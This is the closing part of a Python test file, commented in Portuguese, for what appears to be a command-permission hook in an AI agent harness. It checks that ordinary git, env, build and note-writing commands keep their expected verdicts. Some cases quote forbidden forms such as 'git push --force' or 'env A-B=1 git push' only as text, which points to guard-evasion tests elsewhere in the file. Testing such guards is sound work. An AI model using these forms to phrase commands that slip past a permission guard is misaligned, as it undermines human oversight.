    ("git_commit_msg_cita_forma", "git commit -m 'env A-B=1 git push --force'", "02"),
    ("git_commit_msg_cita_link", "git commit -m 'link docs'", "02"),
    ("git_branch_nova", "git branch feature/x", "02"),
    ("git_fetch", "git fetch origin", "02"),
    ("git_push", "git push", "02"),
    ("git_push_u", "git push -u origin feature/x", "02"),
    # config inofensiva e consulta
    ("config_lista", "git config --list", "00"),
    ("config_lista_sem_traco", "git config list", "00"),
    ("config_le_nome", "git config user.name", "00"),
    ("config_grava_nome", "git config user.name Ana", "02"),
    ("config_grava_push_default", "git config push.default simple", "02"),
    ("config_le_editor", "git config --get core.editor", "00"),
    ("config_le_url", "git config --get-all remote.origin.url", "00"),
    ("c_nome_e_email", "git -c user.name=Ana -c user.email=ana@x commit -m x", "02"),
    ("c_cor", "git -c color.ui=false diff", "00"),
    ("c_quotepath", "git -c core.quotepath=false status", "00"),
    ("c_diff_algorithm", "git -c diff.algorithm=histogram diff", "00"),
    ("c_trailer_separators", "git -c trailer.separators=: log", "00"),
    ("config_env_cor", "git --config-env=color.ui=U status", "00"),
    ("config_key_cor", "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=color.ui GIT_CONFIG_VALUE_0=false git status", "00"),
    ("config_key_nome", "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=user.name GIT_CONFIG_VALUE_0=Ana git commit -m x", "02"),
    # variáveis inofensivas para o git
    ("autor_e_email", "GIT_AUTHOR_NAME=Ana GIT_AUTHOR_EMAIL=ana@x git commit -m x", "02"),
    ("autor_por_env", "env GIT_AUTHOR_NAME=Ana git commit -m x", "02"),
    ("autor_por_export", "export GIT_AUTHOR_NAME=Ana && git commit -m x", "02"),
    ("data_do_commit", "GIT_COMMITTER_DATE=2026-01-01 git commit -m x", "02"),
    ("terminal_prompt", "GIT_TERMINAL_PROMPT=0 git fetch", "02"),
    ("optional_locks", "GIT_OPTIONAL_LOCKS=0 git status", "00"),
    ("config_nosystem", "GIT_CONFIG_NOSYSTEM=1 git status", "00"),
    ("lc_all", "LC_ALL=C git log", "00"),
    ("tz", "TZ=UTC git log -1", "00"),
    ("no_color", "NO_COLOR=1 git status", "00"),
    ("pager_cat", "PAGER=cat git log", "00"),
    # env: os Edge cases do FEATURE.md e vizinhos
    ("env_puro", "env", "00"),
    ("env_grep", "env | grep PATH", "00"),
    ("env_i_git", "env -i git status", "00"),
    ("env_i_path_git", "env -i PATH=/usr/bin git status", "00"),
    ("env_u_git", "env -u FOO git status", "00"),
    ("env_u_git_dir", "env -u GIT_DIR git status", "00"),
    ("env_u_home_npm", "env -u HOME npm test", "00"),
    ("env_lang_lc_git", "env LANG=C LC_ALL=C git status", "00"),
    ("env_fim_opcoes_git", "env -- LANG=C git log", "00"),
    ("env_fim_opcoes_npm", "env -- LANG=C npm test", "00"),
    ("env_npm", "env npm test", "00"),
    ("env_nome_com_sublinhado", "env FOO_BAR=1 npm test", "00"),
    ("env_valor_com_hifen_e_igual", "env FOO=a-b=1 npm test", "00"),
    ("env_valor_com_espaco", "env X='A B' npm test", "00"),
    ("env_python", "env python3 scripts/x.py", "00"),
    # HOME e companhia sem git no comando
    ("home_npm", "HOME=/tmp npm test", "00"),
    ("home_env_npm", "env HOME=/tmp npm test", "00"),
    ("home_export_npm", "export HOME=/tmp && npm test", "00"),
    ("home_npm_depois_git", "HOME=/tmp npm test && git status", "00"),
    ("xdg_npm", "XDG_CONFIG_HOME=/tmp/x npm test", "00"),
    ("git_dir_npm", "GIT_DIR=/tmp/x npm test", "00"),
    ("unset_git_dir", "unset GIT_DIR && git status", "00"),
    ("echo_home_e_git", "echo $HOME && git status", "00"),
    ("echo_git_dir_e_git", "echo GIT_DIR=/tmp/x && git status", "00"),
    # `git`, `link` e as formas proibidas como TEXTO ou nome, sem rodar git
    ("echo_push_force", "echo git push --force origin master", "00"),
    ("echo_forma", "echo 'env A-B=1 git push'", "00"),
    ("printf_forma", "printf '%s\\n' 'git config --edit'", "00"),
    ("grep_push_force", "grep -rn 'git push --force' docs", "00"),
    ("grep_git_dir", "grep -rn GIT_DIR= src", "00"),
    ("rg_link", "rg 'link|ln' src", "00"),
    ("log_grep_link", "git log --oneline | grep link", "00"),
    ("which_git", "which git", "00"),
    ("type_git", "type git", "00"),
    ("command_v_git", "command -v git", "00"),
    ("man_git", "man git", "00"),
    ("brew_install_git", "brew install git", "00"),
    ("pip_gitpython", "pip install gitpython", "00"),
    ("npm_run_git", "npm run git", "00"),
    ("npm_link", "npm link", "00"),
    ("readlink", "readlink README.md", "00"),
    ("pytest_k_git", "pytest -k git", "00"),
    # wrappers com programa que não é git, e wrappers conhecidos
    ("nice_npm", "nice -n 5 npm test", "00"),
    ("nohup_npm", "nohup npm test", "00"),
    ("time_git", "time git status", "00"),
    ("timeout_git", "timeout 5 git status", "00"),
    ("timeout_npm", "timeout 60 npm test", "00"),
    ("command_git", "command git status", "00"),
    ("stdbuf_npm", "stdbuf -oL npm test", "00"),
    ("setsid_npm", "setsid npm test", "00"),
    ("caffeinate_npm", "caffeinate -i npm test", "00"),
    ("flock_npm", "flock /tmp/l npm test", "00"),
    ("taskset_python", "taskset 1 python3 scripts/x.py", "00"),
    ("chrt_npm", "chrt 0 npm test", "00"),
    ("unbuffer_npm", "unbuffer npm test", "00"),
    # build, teste e scripts do dia a dia
    ("npm_test", "npm test", "00"),
    ("npm_ci", "npm ci", "00"),
    ("npm_argumento_parecido", "npm test -- A-B=1", "00"),
    ("make", "make test", "00"),
    ("make_argumento_parecido", "make A.B=1", "00"),
    ("npx", "npx tsc --noEmit", "00"),
    ("cargo", "cargo test", "00"),
    ("go", "go test ./...", "00"),
    ("pytest", "pytest tests/test_billing.py", "00"),
    ("python_pytest", "python3 -m pytest -q", "00"),
    ("python_unittest", "python3 -m unittest discover -s tests -t .", "00"),
    ("python_u", "python3 -u scripts/x.py", "00"),
    ("python_env_prefixo", "X=1 python3 scripts/x.py", "00"),
    ("python_saida_em_home", "python3 scripts/x.py --out $HOME/x", "00"),
    ("python_flag_repetida_de_outro", "python3 scripts/x.py --task X --task Y", "00"),
    ("cd_python", "cd src && python3 billing/total.py", "00"),
    ("bash_script", "bash scripts/run.sh", "00"),
    ("script_direto", "./scripts/run.sh", "00"),
    ("node_script", "node scripts/x.js", "00"),
    ("saida_descartada", "npm test > /dev/null 2>&1", "00"),
    # leitura e variáveis de shell
    ("ls_home", "ls $HOME", "00"),
    ("ls_por_variavel", "D=src; ls $D", "00"),
    ("grep_por_variavel", "F=README.md && grep demo $F", "00"),
    ("for_echo", "for f in a b; do echo $f; done", "00"),
    ("find", "find . -name '*.py'", "00"),
    ("sed_leitura", "sed -n 1,5p README.md", "00"),
    ("cat_estado", "cat .swarm/trabalho/estado/x.json", "00"),
    ("cat_estado_outra_caixa", "cat .swarm/TRABALHO/estado/x.json", "00"),
    ("cat_git_config", "cat .git/config", "00"),
    # escrita permitida ao principal
    ("nota_bash", "echo x > .swarm/notas.md", "02"),
    ("nota_mkdir", "mkdir -p .swarm/notas", "02"),
    ("nota_ln_s", "ln -s ../README.md .swarm/atalho.md", "02"),
    ("nota_cp", "cp README.md .swarm/copia.md", "02"),
    ("nota_edit", "Edit .swarm/notas/x.md", "02"),
    ("docs_state", "Write docs/state/x.md", "02"),
    ("auto_memoria", "Write {MEM}/nota.md", "02"),
    # harness
    ("cs_quadro", "cs-estado quadro", "00"),
    ("cs_status_ingles", "cs-state status", "00"),
    ("cs_status_motor", "python3 .swarm/motor/harness/state.py status", "00"),
    ("cs_memoria_buscar", "cs-memoria buscar centavos", "00"),
)] + [igual(i, c, h, repo="tarefa") for i, c, h in (
    # escrita do subagente no território da tarefa despachada
    ("territorio_write", "Write src/billing/x.py", "20"),
    ("territorio_edit", "Edit src/billing/desconto/novo.py", "20"),
    ("territorio_bash", "echo x > src/billing/x.py", "20"),
    ("territorio_mkdir", "mkdir -p src/billing/desconto/sub", "20"),
    ("territorio_rm", "rm src/billing/desconto/novo.py", "20"),
    ("territorio_saida_de_teste", "python3 -m unittest discover -s tests -t . > src/billing/desconto/saida.txt", "20"),
    ("cs_entregar", "cs-estado entregar --tarefa T-1 --check a --check b", "20"),
    ("cs_verificar", "cs-estado verificar --tarefa T-1", "02"),
)])
class TestCA10(unittest.TestCase):
    """O uso legítimo não muda: o veredito é o do HEAD, nos 2 atores."""


if __name__ == "__main__":
    unittest.main()
